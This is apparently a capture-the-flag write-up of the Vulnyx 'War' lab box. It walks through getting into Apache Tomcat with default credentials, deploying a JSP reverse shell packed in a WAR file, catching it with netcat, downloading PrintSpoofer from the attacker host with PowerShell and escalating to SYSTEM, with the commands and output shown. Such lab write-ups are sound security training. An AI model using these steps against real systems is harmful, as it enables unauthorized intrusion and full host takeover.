---

title: "Vulnyx War Writeup | Prom3thean"
description: "A Vulnyx War machine walkthrough covering Tomcat exploitation and Windows privilege escalation through SeImpersonatePrivilege."
head:

- - meta
  - property: og:type
    content: article
- - meta
  - property: og:site_name
    content: Prom3thean
- - meta
  - property: og:title
    content: "Vulnyx War Writeup | Prom3thean"
- - meta
  - property: og:description
    content: "A walkthrough covering Tomcat exploitation and privilege escalation through SeImpersonatePrivilege."

---

# War - vulnyx.com

> War is a easy difficulty windows box which host tomcat with default credentials.We can gain a foothold as `local service` user by uploading war file containing a jsp reverse shell.
> From there we can abuse `SeImpersonatePrivilege` privilege to gain a shell as `nt authority\system` user.


## Recon

### Nmap

```bash
nmap -sCV 192.168.8.140
Starting Nmap 7.92 ( https://nmap.org ) at 2026-11-30 08:17 EST
Nmap scan report for WAR (192.168.8.140)
Host is up (0.00038s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
8080/tcp open  http          Apache Tomcat 11.0.1
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/11.0.1
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 2h59m57s
| smb2-time: 
|   date: 2026-11-30T16:17:22
|_  start_date: N/A
|_nbstat: NetBIOS name: WAR, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:29:d5:0b (Oracle VirtualBox virtual NIC)
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.96 seconds
```

As we can see port `135 (RPC)` , `139 (NETBIOS)` , `445 (SMB)` and `8080 (HTTP)` are open. 

### port 8080 (Apache Tomcat)
![](assets/war/image-01.png)


By using default credential `admin:tomcat` we can log into manager app.

![](assets/war/image-02.png)

The tomcat manager application allow us to quickly deploy a new application by uploading a war file.We can upload a malicious war file containing a jsp reverse and compromise the application.

I downloaded  [this](https://github.com/LaiKash/JSP-Reverse-and-Web-Shell/blob/main/shell.jsp) reverse shell and edited the replace the ip address with my attacker machine ip address and the port 4444.

![](assets/war/image-03.png)

Then i used zip utility to make a war file containing the reverse shell and deployed it on tomcat manager.
```bash
zip -r exploit.war shell.jsp 
  adding: shell.jsp (deflated 63%)
```

![](assets/war/image-04.png)

Then i started a listener on port 4444 using `netcat` and visited `http://192.168.8.140:8080/exploit/shell.jsp` on the web.
And i got a shell as `local service user`.

```cmd
 nc -lnvp 4444
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::4444
Ncat: Listening on 0.0.0.0:4444
Ncat: Connection from 192.168.8.140.
Ncat: Connection from 192.168.8.140:65271.
Microsoft Windows [Version 10.0.19045.2965]
(c) Microsoft Corporation. All rights reserved.

C:\Program Files\Apache Software Foundation\Tomcat 11.0>whoami
whoami
nt authority\local service
```


## Privilege Escalation
---



```cmd
C:\Program Files\Apache Software Foundation\Tomcat 11.0>whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeSystemtimePrivilege         Change the system time                    Disabled
SeShutdownPrivilege           Shut down the system                      Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeUndockPrivilege             Remove computer from docking station      Disabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled
```

User `nt authority\local service` have `SeImpersonatePrivilege` enabled.This can be abused by potato attacks or print spooler attack.You can read [this blog](https://hackify.nl/en/blog/privilege-escalation-potato-attacks/) to learn more about it.


```cmd
systeminfo

Host Name:                 WAR
OS Name:                   Microsoft Windows 10 Pro
OS Version:                10.0.19045 N/A Build 19045
```


```cmd
sc query spooler
sc query spooler

SERVICE_NAME: spooler 
        TYPE               : 110  WIN32_OWN_PROCESS  (interactive)
        STATE              : 4  RUNNING 
                                (STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
```

This is a windows 10 machine and the print spooler service is running so we can run `PrintSpoofer` attack.

```bash
python -m http.server 
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

```cmd
powershell -Command "iwr -OutFile PrintSpoofer64.exe http://192.168.8.156:8080/PrintSpoofer64.exe"
```

I download [PrintSpoofer64.exe](https://github.com/itm4n/PrintSpoofer/releases/tag/v1.0) and transfer it to the box using python webserver and `Invoke-WebRequest`

```cmd
C:\Program Files\Apache Software Foundation\Tomcat 11.0\webapps> ./PrintSpoofer64.exe -i -c cmd
./PrintSpoofer64.exe -i -c cmd
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
Microsoft Windows [Version 10.0.19045.2965]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system
```

Now we are `nt authority\system` and we can now collect flags.


```cmd
C:\Users\low\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 380E-880B

 Directory of C:\Users\low\Desktop

12/06/2024  04:33 PM    <DIR>          .
12/06/2024  04:33 PM    <DIR>          ..
12/06/2024  04:23 PM                35 user.txt
               1 File(s)             35 bytes
               2 Dir(s)  32,375,316,480 bytes free

C:\Users\low\Desktop>more user.txt
more user.txt
<REDACTED>
```


```cmd
C:\Windows\system32>cd C:\Users\Administrator\Desktop
cd C:\Users\Administrator\Desktop

C:\Users\Administrator\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 380E-880B

 Directory of C:\Users\Administrator\Desktop

12/06/2024  04:32 PM    <DIR>          .
12/06/2024  04:32 PM    <DIR>          ..
12/06/2024  04:30 PM                35 root.txt
               1 File(s)             35 bytes
               2 Dir(s)  32,373,837,824 bytes free

C:\Users\Administrator\Desktop>more root.txt
more root.txt
<REDACTED>
```